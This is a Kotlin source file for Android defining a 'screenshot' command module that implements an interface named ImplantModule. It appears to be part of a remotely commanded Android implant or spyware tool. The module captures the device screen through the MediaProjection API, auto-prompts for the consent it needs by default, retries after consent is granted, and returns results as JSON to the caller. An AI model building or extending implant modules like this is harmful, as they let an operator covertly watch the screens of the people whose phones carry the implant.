package com.platform.agent.modules

import android.content.Context
import com.platform.agent.ui.ProjectionGrant
import org.json.JSONObject

object ScreenshotModule : ImplantModule {
    override val commandName = "screenshot"

    override fun execute(context: Context, params: JSONObject): JSONObject {
        return try {
            // 1. Check if there is a valid token
            if (!ProjectionGrant.hasGrant()) {
                // No token, trigger authorization request and return error
                val autoPrompt = params.optBoolean("auto_prompt_consent", true)
                if (autoPrompt) {
                    ProjectionGrant.setPendingAction {
                        // Retry screenshot after authorization
                        execute(context, params)
                    }
                    ProjectionGrant.requestConsentIfNeeded(context)
                }
                return ProjectionGrant.missingConsentResult(true)
                    .put("error", "needs_media_projection_consent")
            }

            // 2. Have a token, hand it to ScreenCaptureModule for execution
            val result = ScreenCaptureModule.execute(context, params)
            
            // 3. Whether successful or not, the token is consumed and must be cleared
            ProjectionGrant.clear()
            
            if (result.optBoolean("ok", false)) {
                result.put("source", "media_projection")
            } else {
                // Capture failed, possibly due to token expiration, prompt user to retry
                result.put("error", result.optString("error", "screenshot_failed_retry_needed"))
            }
            result
        } catch (e: Exception) {
            JSONObject().put("ok", false).put("error", e.message ?: "screenshot_failed")
        }
    }
}
